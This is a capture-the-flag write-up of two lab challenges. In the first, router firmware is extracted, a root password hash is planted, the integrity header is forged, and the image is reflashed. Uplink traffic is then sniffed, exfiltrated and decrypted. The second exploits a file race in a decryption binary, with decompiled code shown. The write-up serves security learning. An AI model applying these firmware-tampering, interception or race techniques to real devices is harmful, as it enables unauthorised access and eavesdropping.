# King's Chamber / Cockpit
## FrostLink Router
*Difficulty: 4 snowflakes* | *Vulnerabilities and topics covered: Insufficient firmware protection and integrity verification, key leakage, enabling of root password login*

This challenge is one of the few that is locked until we have successfully obtained translations of the 7 inscriptions and correctly translated the eighth glyph. The objective is to capture traffic that has been going through the target router, decrypt the traffic and find the flag.

The starting point is the firmware portal where we get to extract the router's firmware by clicking on the "Extract Firmware" link. The page allows for new firmware to be uploaded and reflashed. We are expected to tamper with the firmware to achieve our goals.

### Firmware Extraction
Once in the firmware extraction screen, we see an image of a router and a choice of tools below. The first thing we need to do is to pick up the screwdriver and click on the four screws one-by-one to open up the router's casing to reveal the PCB. Near the upper right corner is a chip labelled 25Q128. This is a flash memory chip that usually stores the firmware. To extract the firmware, we click on the SOIC-8 clip + CH341A tool, orient it in the right direction, clip it over this chip, choose 3.3V as the target voltage, and click on the "Download Flash" button. We will be prompted to save the image [frostlink-fw-v2.2.3.bin](files/KingsChamber/frostlink-fw-v2.2.3.bin) (SHA256 hash = `156e71824002c053de2f7320329362701abe46b904ba892978b027a2c7dfd3ce`) to disk. Once done, we can leave this portal temporarily.

![Extracted firmware](files/KingsChamber/frostlinkfirmware.png)

Running the tool `binwalk` on this image without any options on this tells us that a compressed SquashFS filesystem could be present starting at offset 16 of this image.

```
$ binwalk frostlink-fw-v2.2.3.bin

   /path/to/frostlink-fw-v2.2.3.bin
--------------------------------------------------------------------------------
DECIMAL                            HEXADECIMAL                        DESCRIPTION
--------------------------------------------------------------------------------
16                                 0x10                               SquashFS 
                                                                      file 
                                                                      system, 
                                                                      little 
                                                                      endian, 
                                                                      version: 
                                                                      4.0, 
                                                                      compression: 
                                                                      xz, inode 
                                                                      count: 
                                                                      2190, 
                                                                      block 
                                                                      size: 
                                                                      262144, 
                                                                      image 
                                                                      size: 
                                                                      12326486 
                                                                      bytes, 
                                                                      created: 
                                                                      2026-03-17 
                                                                      00:58:59
--------------------------------------------------------------------------------

Analyzed 1 file for 85 file signatures (187 magic patterns) in 17.0 milliseconds
```

As we examine the first bytes of this image using `hexdump`, we do see the magic numbers `68 73 71 73` starting at offset 16, indicating the start of the SquashFS filesystem there. 

```
$ hexdump -C frostlink-fw-v2.2.3.bin | head -n 10
00000000  46 52 53 54 56 16 bc 00  05 6e 71 b2 01 00 00 00  |FRSTV....nq.....|
00000010  68 73 71 73 8e 08 00 00  53 a7 b8 69 00 00 04 00  |hsqs....S..i....|
00000020  60 00 00 00 04 00 12 00  c0 06 01 00 04 00 00 00  |`...............|
00000030  9b 18 38 33 00 00 00 00  56 16 bc 00 00 00 00 00  |..83....V.......|
00000040  4e 16 bc 00 00 00 00 00  ff ff ff ff ff ff ff ff  |N...............|
00000050  3e 80 bb 00 00 00 00 00  d4 b9 bb 00 00 00 00 00  |>...............|
00000060  72 0c bc 00 00 00 00 00  30 16 bc 00 00 00 00 00  |r.......0.......|
00000070  08 80 00 00 04 00 01 00  00 00 fd 37 7a 58 5a 00  |...........7zXZ.|
00000080  00 01 69 22 de 36 04 c1  85 c1 08 80 80 10 04 00  |..i".6..........|
00000090  21 01 0c 00 00 00 3a fd  88 c6 e1 ef f0 f0 00 6c  |!.....:........l|
```

Apart from that, we also see the 16-byte file header `46 52 53 54 ...` right at the start. We would have to deal with it later when repackaging the firmware, but for now we shall focus on extracting the filesystem.

To do this, we need to first remove the 16-byte header. This can be done using the Unix `dd` utility using the command `dd if=frostlink-fw-v2.2.3.bin of=frostlink-fw-v2.2.3_2.bin skip=16 bs=1`, which will write the new image to `frostlink-fw-v2.2.3_2.bin`.  Running `unsquashfs frostlink-fw-v2.2.3_2.bin` would then create the directory `squashfs-root` and reproduce the entire filesystem there.

The extracted filesystem has been archived and saved as [squashfs-root-orig.tar.gz](files/KingsChamber/squashfs-root-orig.tar.gz).

### Enumeration
Next we shall go through files in this filesystem and gather everything we need to know. The most interesting files are found in `/opt/frostlink`. More on this later.

First we look at `/etc/passwd`. Only the `root` account has the login shell configured. The remaining accounts are service account. 

```
root:x:0:0:root:/root:/bin/ash
daemon:*:1:1:daemon:/var:/bin/false
ftp:*:55:55:ftp:/home/ftp:/bin/false
network:*:101:101:network:/var:/bin/false
nobody:*:65534:65534:nobody:/var:/bin/false
ntp:x:123:123:ntp:/var/run/ntp:/bin/false
dnsmasq:x:453:453:dnsmasq:/var/run/dnsmasq:/bin/false
logd:x:514:514:logd:/var/run/logd:/bin/false
ubus:x:81:81:ubus:/var/run/ubus:/bin/false

```

We discover from the file `/etc/os-release` that the firmware derived from OpenWrt, a free and open-source Linux operating system usually used for customizing routers.

```
NAME="OpenWrt" 
VERSION="24.10.6" 
ID="openwrt" 
ID_LIKE="lede openwrt" 
PRETTY_NAME="OpenWrt 24.10.6" 
VERSION_ID="24.10.6" 
HOME_URL="https://openwrt.org/" 
BUG_URL="https://bugs.openwrt.org/" 
SUPPORT_URL="https://forum.openwrt.org/" 
BUILD_ID="r29141-81be8a8869" 
OPENWRT_BOARD="x86/64" 
OPENWRT_ARCH="x86_64" 
OPENWRT_TAINTS="" 
OPENWRT_DEVICE_MANUFACTURER="OpenWrt" 
OPENWRT_DEVICE_MANUFACTURER_URL="https://openwrt.org/" 
OPENWRT_DEVICE_PRODUCT="Generic" 
OPENWRT_DEVICE_REVISION="v0" 
OPENWRT_RELEASE="OpenWrt 24.10.6 r29141-81be8a8869" 
OPENWRT_BUILD_DATE="1773709139"
```

From the file listing in `/etc/config`, we find out that dropbear is used to provide SSH service.

```
$ ls etc/config/
dhcp  dropbear  firewall  network  system  wireless
```

From the configuration file for dropbear `/etc/config/dropbear`, we see that this service has been configured to allow password authentication even for the root account! That is not a very secure practice.

```
config dropbear
        option PasswordAuth 'on'
        option RootPasswordAuth 'on'
        option Port '22'
        # No `option Interface` — listen on all interfaces. The stock default binds
        # only 'lan', which this platform doesn't have (management is 'mgmt'/eth0).
```

Important network configuration can be found in `/etc/config/network`. Here we see that interface **`wlan0`** and **`wlan1`** are used for the satellite uplink and client connections respectively, with IP addresses configured as **`10.147.0.2`** and **`10.148.0.1`**. This information will come in useful later on when we have gained access to the running router.

```
config interface 'loopback'
        option device 'lo'
        option proto 'static'
        option ipaddr '127.0.0.1'
        option netmask '255.0.0.0'

# eth0 — uplink management interface (rear ethernet port).
config interface 'mgmt'
        option device 'eth0'
        option proto 'dhcp'

config interface 'mgmt6'
        option device 'eth0'
        option proto 'dhcpv6'
        option reqaddress 'try'
        option reqprefix 'no'

# wlan0 — dish antenna; satellite uplink (STA on FROSTLINK-SAT-0147).
config interface 'satlink'
        option proto 'static'
        option ipaddr '10.147.0.2'
        option netmask '255.255.255.0'

# wlan1 — guest wifi (rubber-duck antennas, AP IcePyramid-Guest).
config interface 'guestnet'
        option proto 'static'
        option ipaddr '10.148.0.1'
        option netmask '255.255.255.0'
```

We can also find in `/etc/config/wireless` the physical layer configurations. Note here that the satellite uplink using interface `wlan0` has no Layer 1 encryption configured. The SSID for the guest network on `wlan1` is `IcePyramid-Guest` with password `snowcone2026`. This may come in useful if we need to decrypt guest network traffic.

```
config wifi-device 'radio0'
        option type 'mac80211'
        option path 'virtual/mac80211_hwsim/hwsim0'
        option channel '1'
        option band '2g'
        option disabled '0'

config wifi-iface 'sta_sat'
        option device 'radio0'
        option network 'satlink'
        option mode 'sta'
        option ifname 'wlan0'
        option ssid 'FROSTLINK-SAT-0147'
        option encryption 'none'

config wifi-device 'radio1'
        option type 'mac80211'
        option path 'virtual/mac80211_hwsim/hwsim1'
        option channel '1'
        option band '2g'
        option disabled '0'

config wifi-iface 'ap_guest'
        option device 'radio1'
        option network 'guestnet'
        option mode 'ap'
        option ifname 'wlan1'
        option ssid 'IcePyramid-Guest'
        option encryption 'psk2'
        option key 'snowcone2026'
```

Finally we examine the files in `/opt/frostlink`. 

```
$ ls opt/frostlink/
announce-mgmt-ip  frostlinkd          satellite.conf
clients.conf      frostlink_proto.py  uplink.key
```

The file `announce-mgmt-ip` is a Bash script that "prints the management interface's address to the console whenever it changes", according to the comments in the script. It's probably for debugging and troubleshooting purposes.

The two configuration files `satellite.conf` and `clients.conf` contain information about the ports, interfaces and IP addresses relating to the up and down links. We already know what the interfaces `wlan0` and `wlan1` are for from other configuration files in `/etc/config`. The information here confirms that. The IP addresses `10.148.0.10-12` appear to be involved in the downlink.

```
# FrostLink ground relay configuration
# Uplink/downlink interface bindings and relay identity for frostlinkd.

uplink_if=wlan0
downlink_if=wlan1
listen_port=9477
sat_id=FL-00147
```

```
# FrostLink downlink roster — maps recipient names to wlan1 client addresses.
# Statically provisioned for this gateway's guest devices. frostlinkd forwards a
# decrypted packet to the address matching its inner "recipient" field; "ALL"
# fans out to every client listed below.
#
#   name          = ip:port
jfrost-tablet     = 10.148.0.10:9477
icecam-07         = 10.148.0.11:9477
thermostat-b2     = 10.148.0.12:9477
```

There are two Python scripts `frostlinkd` and `frostlink_proto.py` --- `frostlinkd` manages the relay as we can see from the comment at the start of this script. We learn here that the uplink packets are encrypted and needs to be decrypted and then re-encrypted before they are forwarded on the downlink. The AES encryption key is found in the file `uplink.key`.

```
#!/usr/bin/env python3
"""frostlinkd — FrostLink satellite relay daemon.

Receives encrypted FLNK packets from the satellite uplink (wlan0), decrypts
each with the uplink key, reads the inner "recipient" field, re-encrypts with a
fresh IV, and forwards the packet to that recipient's address on the downlink
(wlan1). "ALL" fans out to every client in clients.conf. The same static key
encrypts both directions, a fresh IV per packet.

Config (all in this directory):
    uplink.key       32-byte AES-256 key
    satellite.conf   listen_port, interface names, sat_id
    clients.conf     recipient -> ip:port roster
"""
```

The other script `frostlink_proto.py` implements the crypto. We will further examine this file when we are analysing captured traffic later on.

Finally, the 256-bit AES key is found in the file `uplink.key`. We need this key later on.

```
$ hexdump -C uplink.key 
00000000  8e 94 3b 9e b4 a1 89 bf  b2 20 9d 17 58 df 56 ff  |..;...... ..X.V.|
00000010  2d 1a 9c 93 32 78 5d e1  64 c2 d5 6a 7e 9a 4a 9b
```

### Frontdoor Access
Since we have the ability to modify and reflash the firmware, we would like to configure it to allow access. Generally, there are multiple ways to do this, such as creating a new account, allowing key-based SSH authentication in the root account by adding our own key in `$HOME/.ssh/authorized_keys` (not sure if dropbear supports this though), replacing the root's password with our own by tampering with `/etc/shadow` etc. 

In this challenge we opted for the third option as it only requires us to edit one file. To generate the password hash, simply run `openssl passwd -6` and enter the chosen password. The utility will print the hash to screen and we just have to copy and replace the root's hash in `/etc/shadow` with our newly generated hash.

This is what the line in `/etc/shadow` for root might look like after we have replaced the shadow hash with one for the password `fr0stL1NK`. Note that these hashes are salted and a different hash will be generated each time even if the same password was provided.

```
root:$6$8OoxEFb.sk2EuDTR$zC66GM/yZnFt1QUPveBJEP8Q2uW8umkTDl7qL/Z6j23KSjKZqi/1Pq.OOoSxnzvME1uz.BLVeJifyw0PzOZFd1:0:0:99999:7::: 
```

Once done, we save the file and prepare to repackage the firmware.

### Firmware Repackaging
As suggested in one of the hints, the router does not just trust any uploaded firmware.

>The firmware living on the flash chip is the real router, header and all. Extract it, and look for what it validates before it trusts a new image.

After "squashing" our filesystem containing the modified `/etc/shadow` file, we still need to append the header before uploading our image. How is the original 16-byte header derived? To recap, the header of the original firmware is `46 52 53 54 ... 01 00 00 00`

```
$ hexdump -C frostlink-fw-v2.2.3.bin | head -n 10
00000000  46 52 53 54 56 16 bc 00  05 6e 71 b2 01 00 00 00  |FRSTV....nq.....|
00000010  68 73 71 73 8e 08 00 00  53 a7 b8 69 00 00 04 00  |hsqs....S..i....|
```

Various references explain that firmware headers usually contain metadata fields such as magic numbers/values (to indicate the type of image, model etc), length of the image, integrity check bytes etc.

These 16 bytes were presented to an openly available AI tool and it was spot-on in determining the types and positions of the metadata fields.

The first 4 bytes (`46 52 53 54`) are the magic numbers specific to this model of router.

The next four bytes are for the size of the firmware image, excluding the header. This indeed matches the original firmware image which is 12326486 bytes (or 0xbc1656 in hex) in length. In the header, this would be captured in 4-byte little-endian format, and so we have `56 16 bc 00` here.

The four bytes that follows are CRC bytes for integrity check. We can compute the CRC for the SquashFS image using the `rhash` utility. The CRC bytes in the header are the 4-byte little-endian format for the CRC value B2716E05 of the image.

```
$ rhash -C frostlink-fw-v2.2.3_2.bin
; Generated by RHash v1.4.6 on 2026-12-09 at 18:49.08
; Written by Kravchenko Aleksey (Akademgorodok) - http://rhash.sf.net/
;
;     12326486  13:42.43 2026-11-28 frostlink-fw-v2.2.3_2.bin
frostlink-fw-v2.2.3_2.bin B2716E05
```

Finally, the last four bytes `01 00 00 00` are for padding.

We are finally ready to package and upload our modified firmware. Assuming the modified filesystem in the `squashfs-root` directory, we run `mksquashfs squashfs-root frostlink-fw-v2.2.3_mod.bin` command to create the new SquashFS image `frostlink-fw-v2.2.3_mod.bin`.  For the header, we have written a script [genfwheader.py](files/KingsChamber/genfwheader.py) to do that. The 16-byte header is output to the file `header.bin`.

```
$ python genfwheader.py frostlink-fw-v2.2.3_mod.bin
Size = 12386304
Size = 0xbd0000
Size = b'\x00\x00\xbd\x00'
Checksum = 3570991661
Checksum = 0xd4d9022d
Checksum = b'-\x02\xd9\xd4'
Constructed header =
465253540000bd002d02d9d401000000
Header has been output to header.bin
Use the cat command to attach the header to firmware
```

Finally, we construct the FINAL image using the `cat` command to join the header to the SquashFS image: `cat header.bin frostlink-fw-v2.2.3_mod.bin > frostlink-fw-v2.2.3_mod_FULL.bin`

At this point, we can return to the firmware portal to upload the final image [frostlink-fw-v2.2.3_mod_FULL.bin](files/KingsChamber/frostlink-fw-v2.2.3_mod_FULL.bin). The process should complete without any error.

![Modded firmware](files/KingsChamber/modfirmware.png)

### Traffic Capture
Once the modified firmware has been uploaded, we just need to wait a few moments for the router to boot up. Using the IP address (this changes between instances) provided when the challenge instance was spun up, we SSH-ed into the router as `root` using our configured password `fr0stL1NK`.

```
$ ssh root@34.42.84.115
root@34.42.84.115's password:  
BusyBox v1.36.1 (2026-10-22 21:58:03 UTC) built-in shell (ash) 

  ___             _   _    _      _ 
| __| _ ___ __ _| |_| |  (_)_ _ | |__ 
| _| '_/ _ (_-<|  _| |__| | ' \| / / 
|_||_| \___/__/ \__|____|_|_||_|_\_\ 
FrostLink Ground Router  fw v2.2.3 
------------------------------------ 
root@frostlink-gw-0147:~# ls 
root@frostlink-gw-0147:~# ls -al 
drwxr-x---    2 root     root             3 Mar 17  2026 . 
drwxr-xr-x    1 root     root            80 Nov 28 08:35 ..
```

We first list the interfaces to confirm that `wlan0` and `wlan1` are present.

```
# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP qlen 1000
    link/ether 52:54:00:74:c9:56 brd ff:ff:ff:ff:ff:ff
    inet 192.168.76.15/24 brd 192.168.76.255 scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fec0::5054:ff:fe74:c956/64 scope site dynamic noprefixroute 
       valid_lft 86229sec preferred_lft 14229sec
    inet6 fe80::5054:ff:fe74:c956/64 scope link 
       valid_lft forever preferred_lft forever
4: hwsim0: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN qlen 1000
    link/[803] 12:00:00:00:00:00 brd ff:ff:ff:ff:ff:ff
6: wlan0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP qlen 1000
    link/ether 02:00:00:00:00:00 brd ff:ff:ff:ff:ff:ff
    inet 10.147.0.2/24 brd 10.147.0.255 scope global wlan0
       valid_lft forever preferred_lft forever
    inet6 fe80::ff:fe00:0/64 scope link 
       valid_lft forever preferred_lft forever
7: wlan1: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP qlen 1000
    link/ether 02:00:00:00:01:00 brd ff:ff:ff:ff:ff:ff
    inet 10.148.0.1/24 brd 10.148.0.255 scope global wlan1
       valid_lft forever preferred_lft forever
    inet6 fe80::ff:fe00:100/64 scope link 
       valid_lft forever preferred_lft forever

```

To capture traffic traversing the two interfaces, we ran `tcpdump` in the background simultaneously.

```
root@frostlink-gw-0147:~# tcpdump -i wlan0 -w wlan0capture.pcap & 
root@frostlink-gw-0147:~# tcpdump: listening on wlan0, link-type EN10MB (Ethernet), snapshot length 262144 bytes 
root@frostlink-gw-0147:~# tcpdump -i wlan1 -w wlan1capture.pcap & 
root@frostlink-gw-0147:~# tcpdump: listening on wlan1, link-type EN10MB (Ethernet), snapshot length 262144 bytes
```

The `tcpdump` captures were left to run for about 10 minutes before they were terminated. The captures were saved locally to [wlan0capture.pcap](files/KingsChamber/wlan0capture.pcap) and [wlan1capture.pcap](files/KingsChamber/wlan1capture.pcap) before there were exfiltrated using `nc` via an ngrok proxy.

### Traffic Analysis
We took a quick look at the two captures in Wireshark. The capture from `wlan0` (uplink) contains mostly UDP datagrams from 10.147.0.1 (satellite) to 10.147.0.2 (router). The other capture contains ARP request broadcasts asking for the MAC addresses of the guests' IP addresses 10.148.0.10, 10.148.0.11 and 10.148.0.12. It looks like the guest devices were missing! Our analysis shall focus on the uplink traffic.

We observe a certain structure in a Wireshark screenshot of data in a typical datagram here. The first four bytes in the payload are `46 4c 4e 4b`, spelling out `FLNK`, probably for Frostlink. It is followed by bytes that do not change much at certain positions across different payloads, suggesting the presence of metadata.

![UDP](files/KingsChamber/udp.png)

The script [frostlink_proto.py](files/KingsChamber/frostlink_proto.py) from the firmware directory `/opt/frostlink` has the answer in its first lines:

```
"""FrostLink Protocol (FLNK) codec used by frostlinkd.

Wire format:
    0x00  4   Magic "FLNK"
    0x04  2   Version (LE uint16, currently 1)
    0x06  2   Msg type (LE uint16: 0x01 telemetry, 0x02 command, 0x03 beacon)
    0x08  8   Timestamp (unix epoch, LE uint64)
    0x10  16  IV (random per packet)
    0x20  ..  Ciphertext: AES-256-CBC(key=uplink.key, iv=above) of a JSON
              payload, PKCS#7 padded

The inner JSON always carries a "recipient" field (a client name, or "ALL"
for broadcast); frostlinkd routes on it.
"""
```

This description is consistent with what we observed in typical payloads. In the payload in the screenshot above, we now can tell that the IV is `ed be e1 ... 7e b9 96` followed by  data encrypted using AES-256 in CBC mode using the uplink key in the file [uplink.key](files/KingsChamber/uplink.key).

Thankfully the script [frostlink_proto.py](files/KingsChamber/frostlink_proto.py) contains ready-made code we can re-use to decrypt the ciphertext. We extracted only the lines we needed from this script, wrote a wrapper script [extractdata.py](files/KingsChamber/extractdata.py) around it which extracts, decrypts and prints the plaintext. The output was saved to [decrypted.txt](files/KingsChamber/decrypted.txt).

```
$ python extractdata.py wlan0capture.pcap uplink.key > decrypted.txt
$ cat decrypted.txt
...
{
    "sat_id": "FL-00147",
    "recipient": "thermostat-b2",
    "lat": 89.61943,
    "lon": 72.50709,
    "rssi": -72,
    "targets": 967
}
{
    "sat_id": "FL-00147",
    "recipient": "ALL",
    "status": "NOMINAL",
    "directive": "frostlink{c0ld_w4r_in_the_c10uds}"
}
{
    "sat_id": "FL-00147",
    "recipient": "thermostat-b2",
    "lat": 89.78155,
    "lon": 64.35461,
    "rssi": -76,
    "targets": 570
}
...
```

From the decrypted data we obtain the flag **`frostlink{c0ld_w4r_in_the_c10uds}`**.

## Race Condition
*Difficulty: 2 snowflakes* | *Vulnerabilities covered: Race condition, predictable encryption key*

This is a terminal-based challenge. Five encrypted files `file1.enc`,  `file2.enc`,  `file3.enc`,  `file4.enc` and `file5.enc` are found in the home directory together with the decryption tool `decrypt`. Strangely, the binary decrypts only the first four but refuses to open the fifth file `file5.enc`. The objective is to decrypt and find out the content of the fifth file.

When run normally (`./decrypt fileN.enc`), the tool prints the content of the four encrypted files:
- `Peppermint packet logs, batch 1`
- `Tinsel transit manifest, batch 2`
- `Workshop queue telemetry, batch 3`
- `Reindeer routing memo, batch 4`

For `file5.enc`, we get the `Unknown file` error message

The hints for this challenge suggest the presence of some temporary files created while the tool runs. We can reveal its presence by allowing the decryption and file listing to proceed asynchronously using Bash shell's `&` operator.

```
./decrypt file1.enc & sleep 1; ls
```

The above command runs the decryption tool but puts it into the background. At the same time, it runs the second part of this command --- wait for 1 second before listing the content of the current directory. We discover that a file named `meta.txt` is being created while the tool runs. What is in this file?

```
./decrypt file1.enc & sleep 1; cat meta.txt
```

Using the above command, we managed to reveal the content of this elusive file, which is of this format:

```
file=fileN.enc
hash=abcd....1234
```

The first line shows the filename of the file getting decrypted. The second line shows a 64-character hex-encoded string that is different for each file. For `file1.enc` its `88bf...85f6`, for `file2.enc` its `e002...d3a1` etc.

To understand the program logic a bit better, we performed a few mini-experiments.

### Test Case 1: Rename `file5.enc` as `file1.enc` and attempt decryption

Does the tool check only the filename before proceeding to decrypt? The temporary file `meta.txt` was still produced in this case and it had the same content as before (i.e. it shows `file=file1.enc` and `hash=88bf...85f6`), but no decryption text was output. So something else decides if the file gets decrypted, and its not just the filename.

### Test Case 2: Create a symbolic link named `file1.enc` to `file5.enc` and attempt to decrypt `file1.enc`

The results were the same as the previous test case. There was no decryption and we observed that `meta.txt` had the same content.

### Test Case 3: Rename `file1.enc` to `file1.enc.bak` and attempt to decrypt the file

The temporary file `meta.txt` was not created and we got the `Unknown file` error.

What could be that 64-character hex-encoded string in `meta.txt` ?

After some poking around, we discovered that this string is fact the SHA256 hash of the filename!

```
$ echo -n "file1.enc" | sha256sum
88bf5af78765c7994e13112bb39c5dbf98c330d41c50da16cbdcbb2ec05a85f6  -
```

The hashes observed in the respective `meta.txt` files all match the hashes of the filenames.

We ran the command `strings` on the `decrypt` binary and found strings such as `SHA256`, `EVP_aes_256_cbc`, `File=%s`, `Hash=%s`, `File=%127s`, `File=%127s`, and the filenames `file1.enc`, `file2.enc`, `file3.enc` and `file4.enc`. So this binary runs SHA256 on the filenames, and it appears that the filenames are hardcoded in the code so that the program knows which files are permitted for decryption. The files are probably encrypted using AES-256 in CBC mode.

From the results of the test cases, we deduce that the binary probably checks the filename before deciding to proceed with decryption and the creation of the `meta.txt` file. It will only proceed to decrypt a file if the filename is one of the four whitelisted ones. However, decryption may still fail, as we observed in Test Cases 1 and 2.

Also, why would renaming the file in Test Case 3 cause an `Unknown file` error? It is still the same file which `decrypt` is fully capable of decrypting.

Since AES-256 is used, where is the encryption key?

Putting everything together, we finally realize that the hash in `meta.txt` is in fact the key! The binary `decrypt` does not store the key. The encryption key for the files are derived from the SHA256 hash of their filenames. Not a very secure way to generate the keys, but that is how it works here. This is *quite likely* the program logic:

1. Check that filename is one of the whitelisted ones
2. Compute the SHA256 hash of the filename and save it in `meta.txt`
3. Read the hash/key from `meta.txt`
4. Proceed to decrypt the file
5. Delete `meta.txt`

To decrypt `file5.enc`, we can replace `meta.txt` with our own using the `cp` command while the decryption program is running. The program has to "think" it is decrypting a whitelisted file but use a key introduced by us. Timing is key as the copying has to be done AFTER the program generates its own `meta.txt` but BEFORE the program reads the key from the file. There is only small window of opportunity and may require a bit of trial and error to succeed, as in most race condition vulnerabilities.

Creating our own `meta.txt` can be done on the command line. We saved it to `meta.txt.new`.

![Creating meta.txt](files/KingsChamber/race1.png)

Then we created a symbolic link from `file1.enc` to `file5.enc` and ran `decrypt` on `file1.enc` asynchronously with the `cp` operation. The program dutifully decrypted `file5.enc` and printed the content `snowcap`, which is the flag for this challenge.

![Creating meta.txt](files/KingsChamber/race2.png)

With this, Rose Mold presents to us the translated glyph on **Inscription 7**:

> **The surveilling stars ascend the watcher to ruler of the world.**

### Alternative method
Instead of guessing the internals of the binary we can exfiltrate it and perform static analysis. Although networking options are quite limited in the terminal, exfiltration of small binaries is still possible with the help of in-browser functionalities as well as command line utilities such as `base64` and `gzip`. The decrypt binary is saved [here](files/KingsChamber/decrypt) and its SHA256 hash is `0678e03b655ba4e435f4846e7aa332600f9bbf0a5e2de451860a794776788031`.

Using Ghidra, we managed to decompile this binary into C code which is saved as [decrypt.c](files/KingsChamber/decrypt.c) here. The decompilation tool indicates the entry point to be the function `undefined8 FUN_001011d0(int param_1,undefined8 *param_2)`

In `FUN_001011d0` the input filename `param2[1]` is compared to the four permitted filenames. If it matches none, the program exits. But if there is a match, this filename string is copied to another string `local_98` and passed to another function `FUN_00101730`.

```
undefined8 FUN_001011d0(int param_1,undefined8 *param_2)

{
  char *__s1;
  int iVar1;
  undefined8 uVar2;
  undefined1 local_a8 [16];
  char local_98 [136];
  
  puts("=== Santa Secure Decryptor ===");
  if (param_1 == 2) {
    __s1 = (char *)param_2[1];
    iVar1 = strcmp(__s1,"file1.enc");
    if (iVar1 != 0) {
      iVar1 = strcmp(__s1,"file2.enc");
      if (iVar1 != 0) {
        iVar1 = strcmp(__s1,"file3.enc");
        if (iVar1 != 0) {
          iVar1 = strcmp(__s1,"file4.enc");
          if (iVar1 != 0) {
            puts("Unknown file.");
            goto LAB_00101292;
          }
        }
      }
    }
    puts("Decrypting...");
    local_a8[0] = 0;
    snprintf(local_98,0x80,"%s%s",local_a8,__s1);
    FUN_00101730(local_98);
    puts("\nDone.");
    uVar2 = 0;
  }
  else {
    printf("Usage: %s <file1.enc|file2.enc|file3.enc|file4.enc>\n",*param_2);
LAB_00101292:
    uVar2 = 1;
  }
  return uVar2;
}
```

The function `FUN_00101730(undefined8 param_1)` takes the input filename as an argument. It creates the local string variable `acStack_368` that stores the string `meta.txt` (`0x7478742e6174656d` in little endian) and passes both our filename `fileN.enc` and the address of string `local_348` (defined earlier on) to another function `FUN_00101460`. Two lines are then written in the `meta.txt` file: `file=fileN.enc` and `hash=<local_348>` --- see the first `fopen` statement. The string at address `local_348` would have been modified by `FUN_00101460` before it gets written to the file. Then the program waits for 3 seconds.

Further down in the code, the program opens the file `meta.txt` using the second `fopen` statement. The first two lines in `meta.txt` are read using the two `fgets` statements and the two strings saved to `local_2a8` and `local_2f8`. These are passed to another function `FUN_00101610`. These strings *should be* the same ones saved to the file before: `fileN.enc` and `local_348`. So the strings `local_348` *should be* the same  as `local_2f8` if the file `meta.txt` did not change.

```
...
  local_128[8] = 0;
  local_128._0_8_ = 0x7478742e6174656d;
  strcpy(acStack_368,local_128);
  FUN_00101460(param_1,local_348);
  pFVar1 = fopen(acStack_368,"w");
  if (pFVar1 != (FILE *)0x0) {
    fprintf(pFVar1,"file=%s\n",param_1);
    fprintf(pFVar1,"hash=%s\n",local_348);
    fclose(pFVar1);
    sleep(3);
    local_228 = (undefined1  [16])0x0;
...
    local_48 = (undefined1  [16])0x0;
    local_38 = (undefined1  [16])0x0;
    pFVar1 = fopen(acStack_368,"r");
    if (pFVar1 != (FILE *)0x0) {
      fgets(local_228,0x100,pFVar1);
      fgets(local_128,0x100,pFVar1);
      fclose(pFVar1);
      unlink(acStack_368);
      local_2a8 = (undefined1  [16])0x0;
      local_298 = (undefined1  [16])0x0;
...
      local_2d8 = (undefined1  [16])0x0;
      local_2c8 = (undefined1  [16])0x0;
      local_2b8 = 0;
      __isoc99_sscanf(local_228,"file=%127s",local_2a8);
      __isoc99_sscanf(local_128,"hash=%64s",local_2f8);
      FUN_00101610(local_2a8,local_2f8);
      return;

```

We will not go into `FUN_00101460` in detail since it is just a function that computes the SHA256 hash over the filename string `fileN.enc` and writes the hex encoded hash to  `local_348`, which gets written to `meta.txt` in the line `hash=<SHA256 hash>`.

If `meta.txt` does not change within the 3 second window, the other function `FUN_00101610` opens `fileN.enc` and performs decryption using AES-256 in CBC mode with the SHA256 hash as the key and all 0s as the initialization vector. It then prints the plaintext to stdout.

This is the high level hierarchy of the key functions in this program:

>`undefined8 FUN_001011d0(int param_1,undefined8 *param_2) // entry point` 
>>`void FUN_00101730(undefined8 param_1) // generates meta.txt, does hashing and decryption with the help of FUN_00101460 and FUN_00101610`
>>>`void FUN_00101460(uchar *param_1,char *param_2) // generates SHA256 hash`
>>>`void FUN_00101610(char *param_1,undefined8 param_2) // performs decryption`

If we replace the function arguments with contextual placeholders, we have:

>`undefined8 FUN_001011d0(int param_1,<cmd line input>) // entry point` 
>>`void FUN_00101730(<input filename fileN.enc>) // generates meta.txt, does hashing and decryption with the help of FUN_00101460 and FUN_00101610`
>>>`void FUN_00101460(<input filename fileN.enc>,<address to hash of "fileN.enc">) // generate SHA256 hash of the "fileN.enc" string`
>>>`void FUN_00101610(<input filename fileN.enc read from meta.txt>,<address to hash read from meta.txt>) // decrypts fileN.enc using hash as key`

In summary, the program does what we guessed it does. It reads the command line argument and only proceeds if it matches one of the four filenames. Then it computes the SHA256 hash of the input filename string `fileN.enc` and outputs the filename and hash to `meta.txt`. It pauses for 3 seconds and opens `meta.txt` to read these information and proceeds to decrypt the filename as provided in `meta.txt` using the key also read from `meta.txt`.

The 3 seconds pause allows us to replace `meta.txt` with one of our choice and lead the program to decrypt `file5.enc`. The encryption keys of the files are derived from the filenames and are too predictable and insecure.












